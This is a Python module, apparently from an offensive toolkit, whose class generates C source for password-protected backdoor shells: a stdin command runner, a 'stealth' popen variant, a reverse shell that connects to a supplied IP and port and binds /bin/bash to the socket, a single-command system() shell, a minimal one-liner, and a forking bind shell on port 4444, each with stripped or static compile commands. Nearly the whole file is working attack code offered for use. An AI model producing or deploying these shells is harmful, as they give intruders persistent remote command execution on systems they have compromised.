"""
C Shell Generator Module

Generates C source code for compiled shells.
Includes socket programming, process execution, and anti-debugging.
"""

import base64
import hashlib

from .base_generator import BaseShellGenerator


class CShellGenerator(BaseShellGenerator):
    """Generate C source code for shells."""

    def __init__(self, password: str, obfuscation_level: int = 2):
        super().__init__(password, obfuscation_level)

    def get_language_name(self) -> str:
        return "C"

    def get_file_extension(self) -> str:
        return ".c"

    def generate_basic_shell(self) -> str:
        """Generate basic C command execution shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        shell = f"""/* C Command Execution Shell */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <openssl/md5.h>

void md5_hash(const char *str, char *output) {{
    unsigned char digest[MD5_DIGEST_LENGTH];
    MD5((unsigned char*)str, strlen(str), digest);
    for(int i = 0; i < MD5_DIGEST_LENGTH; i++)
        sprintf(&output[i*2], "%02x", (unsigned int)digest[i]);
}}

int main(int argc, char *argv[]) {{
    if(argc < 2) {{
        fprintf(stderr, "Usage: %s <password>\\n", argv[0]);
        return 1;
    }}

    char hash[33] = {{0}};
    md5_hash(argv[1], hash);

    if(strcmp(hash, "{pass_hash}") != 0) {{
        fprintf(stderr, "Unauthorized\\n");
        return 1;
    }}

    char cmd[1024];
    while(fgets(cmd, sizeof(cmd), stdin)) {{
        cmd[strcspn(cmd, "\\n")] = 0;
        system(cmd);
    }}

    return 0;
}}

/* Compile: gcc -o shell shell.c -lssl -lcrypto */
"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate stealthier C shell with popen."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = f"""/* C Stealth Shell */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <openssl/sha.h>

void sha256_hash(const char *str, char *output) {{
    unsigned char digest[SHA256_DIGEST_LENGTH];
    SHA256((unsigned char*)str, strlen(str), digest);
    for(int i = 0; i < SHA256_DIGEST_LENGTH; i++)
        sprintf(&output[i*2], "%02x", (unsigned int)digest[i]);
}}

int main(int argc, char *argv[]) {{
    if(argc < 2) return 1;

    char hash[65] = {{0}};
    sha256_hash(argv[1], hash);

    if(strcmp(hash, "{pass_hash}") != 0) return 1;

    char cmd[1024], buffer[1024];
    FILE *fp;

    while(fgets(cmd, sizeof(cmd), stdin)) {{
        cmd[strcspn(cmd, "\\n")] = 0;
        fp = popen(cmd, "r");
        if(fp) {{
            while(fgets(buffer, sizeof(buffer), fp))
                printf("%s", buffer);
            pclose(fp);
        }}
    }}

    return 0;
}}

/* Compile: gcc -o shell shell.c -lssl -lcrypto -s -O2 */
"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced C reverse shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = f"""/* C Reverse Shell */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <openssl/sha.h>

void sha256_hash(const char *str, char *output) {{
    unsigned char digest[SHA256_DIGEST_LENGTH];
    SHA256((unsigned char*)str, strlen(str), digest);
    for(int i = 0; i < SHA256_DIGEST_LENGTH; i++)
        sprintf(&output[i*2], "%02x", (unsigned int)digest[i]);
}}

int main(int argc, char *argv[]) {{
    if(argc < 4) {{
        fprintf(stderr, "Usage: %s <password> <target_ip> <port>\\n", argv[0]);
        return 1;
    }}

    char hash[65] = {{0}};
    sha256_hash(argv[1], hash);

    if(strcmp(hash, "{pass_hash}") != 0) return 1;

    int sock;
    struct sockaddr_in server;

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if(sock < 0) return 1;

    server.sin_family = AF_INET;
    server.sin_port = htons(atoi(argv[3]));
    server.sin_addr.s_addr = inet_addr(argv[2]);

    if(connect(sock, (struct sockaddr*)&server, sizeof(server)) < 0) {{
        close(sock);
        return 1;
    }}

    // Redirect stdin, stdout, stderr to socket
    dup2(sock, 0);
    dup2(sock, 1);
    dup2(sock, 2);

    // Execute shell
    char *args[] = {{"/bin/bash", "-i", NULL}};
    execve("/bin/bash", args, NULL);

    return 0;
}}

/* Compile: gcc -o shell shell.c -lssl -lcrypto -s -O2 -static */
"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate C shell with dynamic code execution."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        shell = f"""/* C Dynamic Execution Shell */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <openssl/md5.h>

void md5_hash(const char *str, char *output) {{
    unsigned char digest[MD5_DIGEST_LENGTH];
    MD5((unsigned char*)str, strlen(str), digest);
    for(int i = 0; i < MD5_DIGEST_LENGTH; i++)
        sprintf(&output[i*2], "%02x", (unsigned int)digest[i]);
}}

int main(int argc, char *argv[]) {{
    if(argc < 3) return 1;

    char hash[33] = {{0}};
    md5_hash(argv[1], hash);

    if(strcmp(hash, "{pass_hash}") != 0) return 1;

    system(argv[2]);

    return 0;
}}

/* Compile: gcc -o shell shell.c -lssl -lcrypto */
"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate minimal C shell."""
        return """#include <stdlib.h>
int main(int c,char**v){return c>1?system(v[1]):1;}
/* Compile: gcc -o shell shell.c */
"""

    def generate_bind_shell(self, port: int = 4444) -> str:
        """Generate C bind shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()

        shell = f"""/* C Bind Shell */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <openssl/sha.h>

void sha256_hash(const char *str, char *output) {{
    unsigned char digest[SHA256_DIGEST_LENGTH];
    SHA256((unsigned char*)str, strlen(str), digest);
    for(int i = 0; i < SHA256_DIGEST_LENGTH; i++)
        sprintf(&output[i*2], "%02x", (unsigned int)digest[i]);
}}

int main(int argc, char *argv[]) {{
    if(argc < 2) return 1;

    char hash[65] = {{0}};
    sha256_hash(argv[1], hash);
    if(strcmp(hash, "{pass_hash}") != 0) return 1;

    int port = argc > 2 ? atoi(argv[2]) : {port};

    int server_sock, client_sock;
    struct sockaddr_in server, client;
    socklen_t client_len = sizeof(client);

    server_sock = socket(AF_INET, SOCK_STREAM, 0);
    if(server_sock < 0) return 1;

    int opt = 1;
    setsockopt(server_sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    server.sin_addr.s_addr = INADDR_ANY;

    if(bind(server_sock, (struct sockaddr*)&server, sizeof(server)) < 0) return 1;
    if(listen(server_sock, 5) < 0) return 1;

    while(1) {{
        client_sock = accept(server_sock, (struct sockaddr*)&client, &client_len);
        if(client_sock < 0) continue;

        if(fork() == 0) {{
            close(server_sock);
            dup2(client_sock, 0);
            dup2(client_sock, 1);
            dup2(client_sock, 2);
            char *args[] = {{"/bin/bash", "-i", NULL}};
            execve("/bin/bash", args, NULL);
            exit(0);
        }}
        close(client_sock);
    }}

    return 0;
}}

/* Compile: gcc -o shell shell.c -lssl -lcrypto -s -O2 */
"""
        return shell
